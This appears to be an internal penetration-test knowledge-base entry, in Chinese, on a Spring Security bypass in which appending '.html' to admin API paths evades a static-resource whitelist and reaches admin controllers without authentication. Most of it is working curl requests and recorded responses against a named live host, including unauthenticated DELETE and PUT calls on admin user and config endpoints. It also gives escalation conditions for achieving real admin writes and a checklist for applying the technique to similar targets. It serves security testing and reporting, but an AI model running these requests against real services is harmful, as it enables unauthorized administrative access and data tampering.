# Spring Security /**/*.html 白名单 + MVC 后缀匹配关闭 → 未认证穿透 admin 控制器（读面 + 写动词）

## 原理

- Spring Security 侧有一条「静态资源后缀」放行规则，形如：
  - `http.authorizeRequests().antMatchers("/**/*.html").permitAll()`，或
  - `PathRequest.toStaticResources().atCommonLocations()` 派生出的后缀白名单。
- **该 matcher 只匹配 path，不匹配 HTTP method**。所以不只 GET，PUT / DELETE 也一样放行——这是把 medium 的「只读穿透」升到 critical 的「未认证写」的关键。
- Spring MVC 侧后缀匹配已关闭（Spring Boot ≥2.6 默认 `useSuffixPatternMatch=false`），因此 URI 末尾的 `.html` **不会被剥掉**，而是原样作为路径的一部分交给 handler 匹配。
- 当 admin 路由的最后一个路径段是 `@PathVariable`：
  - `/api/admin/users/{address}`（DELETE / PUT）
  - `/api/admin/{x}configs/{id}`（DELETE / PUT）
  - `/api/admin/pending-rewards/payout-batches/{id}`
  - `/api/admin/pending-rewards/claim-jobs/{id}`
  - `/api/admin/pending-rewards/claim-jobs/by-tx-hash/{hash}`
  在变量值后直接拼字面量 `.html`，安全层看到 URI 以 `.html` 结尾 → permitAll 放行；DispatcherServlet 仍按 `{id}` 匹配成功，于是**未认证请求执行到了 admin 控制器方法**。
- 代价（止损点）：`.html` 被併进路径变量值（`"1.html"`、`"0x1111….html"`、`"999999.html"`），变量又被用作精确查询键 / 地址格式校验，因此查不到记录或校验失败，只回业务错误 JSON。鉴权层已被绕过，本轮数据零变更。

## 复现 A：读面（2026-11-11 task#245 实测，目标 api.web3fund.top）

```bash
T=https://api.web3fund.top
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'

# ① 基线：被鉴权层拦
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$T/api/admin/pending-rewards/payout-batches/1"
# → HTTP/2 401，Content-Length: 0，空体
#   sha256=e3b0c44298fc1c149afbf4c8996fb924...

# ② 同一路径末尾拼 .html：控制器执行
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$T/api/admin/pending-rewards/payout-batches/1.html"
# → HTTP/2 404，content-type: application/json，27B
#   {"error":"Batch not found"}

# ③ 第二条路由并排复验
curl -sS --noproxy '*' --path-as-is -A "$UA" -w '\n[%{http_code}]\n' \
  "$T/api/admin/pending-rewards/claim-jobs/1"            # → 401 / 0B
curl -sS --noproxy '*' --path-as-is -A "$UA" -w '\n[%{http_code}]\n' \
  "$T/api/admin/pending-rewards/claim-jobs/1.html"       # → 404 / 25B {"error":"Job not found"}

# ④ 零知识对照：证明是「后缀白名单」而不是「这条路由恰好开放」
curl -sS --noproxy '*' --path-as-is -A "$UA" -w '\n[%{http_code}]\n' "$T/api/admin/zzq9x7"
# → 401 / 0B
curl -sS --noproxy '*' --path-as-is -A "$UA" -w '\n[%{http_code}]\n' "$T/api/admin/zzq9x7.html"
# → 404 / application/json / {"timestamp":"...","status":404,"error":"Not Found","path":"/api/admin/zzq9x7.html"}
#   BasicErrorController 回显了原始 path，说明 .html 请求已穿过安全层进入 MVC
```

## 复现 B：写动词（2026-11-12 task#198 / finding#757 实测，severity→critical）

无 Cookie、无 Authorization、无 Token；`--noproxy '*' --path-as-is`；8 发单发间隔 13s，无重试。

```bash
T=https://api.web3fund.top
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'

# 1) GET（路由存在，但不接受 GET）
curl -sS --noproxy '*' --path-as-is -A "$UA" -w '\n[%{http_code}]\n' \
  "$T/api/admin/users/0x1111111111111111111111111111111111111111.html"
# → HTTP/2 405 {"timestamp":"2026-11-12T16:55:22.167+08:00","status":405,"error":"Method Not Allowed",
#              "path":"/api/admin/users/0x1111....html"}

# 2) OPTIONS：暴露该路由允许的写动词
curl -sS --noproxy '*' --path-as-is -A "$UA" -X OPTIONS -D - -o /dev/null \
  "$T/api/admin/users/0x1111111111111111111111111111111111111111.html"
# → HTTP/2 200，content-length: 0，allow: PUT,DELETE,OPTIONS

# 3) 未认证 DELETE：回控制器自身的地址校验错误 → 写 handler 已执行
curl -sS --noproxy '*' --path-as-is -A "$UA" -X DELETE -D - \
  "$T/api/admin/users/0x1111111111111111111111111111111111111111.html"
# → HTTP/2 400，Content-Type: application/json
#   {"error":"用户地址 格式无效"}
#   注意 body 不是 {"timestamp","status","error","path"} 通用错误页，也不是 401 空体

# 4) 未认证 PUT：错误来自 JSON 反序列化/MVC 参数绑定，非鉴权层
curl -sS --noproxy '*' --path-as-is -A "$UA" -X PUT -H 'Content-Type: application/json' \
  --data-binary '[' "$T/api/admin/users/0x1111111111111111111111111111111111111111.html"
# → HTTP/2 400 {"timestamp":"...","status":400,"error":"Bad Request",
#              "path":"/api/admin/users/0x1111...html"}

# 5) 第二个 admin 家族，同样穿透
curl -sS --noproxy '*' --path-as-is -A "$UA" -X OPTIONS -D - -o /dev/null \
  "$T/api/admin/systemconfigs/999999.html"        # → 200 allow: DELETE,PUT,OPTIONS
curl -sS --noproxy '*' --path-as-is -A "$UA" -X DELETE -D - \
  "$T/api/admin/systemconfigs/999999.html"
# → HTTP/2 500 {"timestamp":"...","status":500,"error":"Internal Server Error",
#              "path":"/api/admin/systemconfigs/999999.html"}

# 6) 反例：该家族没有写面
curl -sS --noproxy '*' --path-as-is -A "$UA" -X OPTIONS -D - -o /dev/null \
  "$T/api/admin/pending-rewards/claim-jobs/__nonexistent__.html"   # → 200 allow: GET,HEAD,OPTIONS
curl -sS --noproxy '*' --path-as-is -A "$UA" -X DELETE -D - \
  "$T/api/admin/pending-rewards/claim-jobs/__nonexistent__.html"   # → 405，allow: GET
```

bundle 原文佐证调用点（admin bundle chunk：Users、SystemConfigs、ClaimJobs）：

```
G.delete(`/admin/users/${e.address}`)
G.put(`/admin/users/${a.address}`, r)
k.delete(`/admin/${s}configs/${e.id}`)
```

## 响应形态判别表（本靶标实测）

| 请求 | HTTP | Body | 含义 |
|---|---|---|---|
| `/api/admin/pending-rewards/payout-batches/1` | 401，0B | 空 | 安全层拦截（基线） |
| `/api/admin/pending-rewards/payout-batches/1.html` | 404 | `{"error":"Batch not found"}` | **admin 控制器已执行** |
| `/api/admin/claim-jobs/1.html` | 404 | `{"error":"Job not found"}` | 同上，另一条 admin 路由 |
| `/api/admin/zzq9x7` | 401，0B | 空 | 对照 |
| `/api/admin/zzq9x7.html` | 404 | BasicError JSON，含原始 `path` | 穿过安全层，无对应 handler |
| `GET /api/admin/users/0x111…html` | 405 | `{"status":405,...,"path":"…html"}` | 路由存在、GET 不允许 |
| `OPTIONS /api/admin/users/0x111…html` | 200 | `allow: PUT,DELETE,OPTIONS` | **写路由在穿透范围内** |
| `DELETE /api/admin/users/0x111…html` | 400 | `{"error":"用户地址 格式无效"}` | **写 handler 已执行**，校验失败未改数据 |
| `PUT /api/admin/users/0x111…html`（body `[`） | 400 | BasicError JSON | 已进入 MVC 参数绑定/反序列化 |
| `OPTIONS /api/admin/systemconfigs/999999.html` | 200 | `allow: DELETE,PUT,OPTIONS` | 第二个写家族 |
| `DELETE /api/admin/systemconfigs/999999.html` | 500 | BasicError JSON | 写 handler 已执行（后端异常） |
| `OPTIONS /api/admin/pending-rewards/claim-jobs/x.html` | 200 | `allow: GET,HEAD,OPTIONS` | 反例：该家族无写面 |
| `DELETE` 同上 | 405 | `allow: GET` | 反例 |
| `/api/admin/x/1.HTML` | 401，0B | 空 | 后缀大小写敏感 |
| `/api/admin/x/1.htm`、`1.json` | 401，0B | 空 | 只认 `.html` |
| `/api/admin/x/1.js` | 404 | nginx HTML | 静态后缀被边缘直接拦，未到应用 |
| `/api/admin/x/1;.html`、`1%3B.html`、`1;x=.html`、`1;jsessionid=x.html` | 401，0B | 空 | 分号内容被安全层剥离 |
| `/api/admin/x/1%00.html` | 400 | nginx HTML | 空字节被前置拒绝 |
| `/api/admin/x/1.html/` | 404 | 控制器业务 JSON | 末尾斜杠被容忍 |
| `/api/admin/x/1.html?x=1` | 404 | 控制器业务 JSON | query 不影响 |

## 判据（一眼定成败）

1. 基线 `401 + Content-Length: 0 + 空体` = 鉴权层在工作。
2. 加 `.html` 后拿到 **application/json 且 body 不是 `{"timestamp","status","error","path"}` 通用页** = 已穿过安全层并执行到具体 handler。
3. 写动词的判据是 **4xx/5xx 且 body 为控制器业务消息**（如中文「用户地址 格式无效」），而不是 401 空体。
4. `OPTIONS` 的 `Allow` 头是「该路由有哪些方法」的最廉价证据源，先用它筛，再决定要不要发写请求。

## 边界与升级路径

- **成立**：安全过滤器对 GET/HEAD/OPTIONS/PUT/DELETE **无差别**放行；请求进入 DispatcherServlet 并执行到 admin 写控制器方法（users、systemconfigs 两个家族）。
- **不成立（本轮止损点）**：`.html` 併入 `@PathVariable`，`user address` 校验与 `id` 解析在拿到干净值之前就失败 → 本轮**零数据变更、未取得管理员数据**。
- **升级为实打实未认证 admin 写的条件**（任一）：
  1. 后端以 PUT **body 内的 address** 为准（path 变量只用于日志/回显）→ 直接改任意用户；
  2. 后端在校验前 strip 后缀（`endsWith(".html")` 截断、`split("\\.")[0]`、`parseLong` 前清洗）；
  3. 存在「末段变量 + 忽略未知后缀」的路由，或变量并非精确查询键；
  4. 无变量的 admin 写路由（`POST/PUT /api/admin/xxx`）落在白名单内且被以 `xxx.html` 命中（用 BasicError 404 先筛）。
- **反向确认**：若某 admin 家族 OPTIONS 只回 `GET,HEAD,OPTIONS`，说明没有写面，别浪费请求。

## 同类目标快速套用

1. 任意路径打到 401 空体 → 试 `/<rando>.html` 与 `/<rando>` 的 401 vs 404-json 对照；
2. grep 前端 bundle 里的 `/admin/...${var}` 与 `delete(`/`put(` 调用点，挑变量在末段的路由；
3. 先 `OPTIONS` 看 `Allow`，读面成对请求看是否出现**控制器业务 JSON**；
4. 写面只用**保证不存在**的标识（`0x1111…`、`999999`、`__nonexistent__`），并故意发非法 body，确保不可能落库；
5. 变量污染则记录「鉴权层绕过、写 handler 可达、数据不可达」，不要写成「已删除/已修改」。

## 与既有知识的关系

- 本条 id=1206 原为 medium「只读穿透」（task#245 / finding#631），其中「OPTIONS 回 Allow: PUT,DELETE,OPTIONS，但未发写请求」的待验证项，已由 task#198 / finding#757 补齐 → 升级 critical。
- 同目标 negative 条目 id=1081 的结论「/api/admin/** 全 401」应限定为「**非 .html 结尾**」；其 90 条路径矩阵与 10 种 `../`、`%2e%2e`、`..;/`、`%2f` 归一化变体均未覆盖本形态，两者不矛盾。
- letspay（id=786）是同类「后缀白名单绕过」但作用于自研 token 过滤器 + actuator，可交叉印证该模式在 Spring 生态很常见；nanac.memenana（id=1293）是同一模式的低配版（只放行到 MVC 壳，动态端点仍 404），可用于对比「白名单存在但 handler 不可达」时的报告口径。

## 报告口径建议

- 只拿到 `OPTIONS allow: PUT,DELETE`：写「写路由在穿透范围内（未验证执行）」，medium。
- 拿到写动词的**控制器业务错误**：写「未认证请求已执行到 admin 写处理器，因路径变量被 .html 污染导致校验失败、未产生数据变更」，high。
- 拿到数据变更/回读：写「未认证 admin 写」，critical。
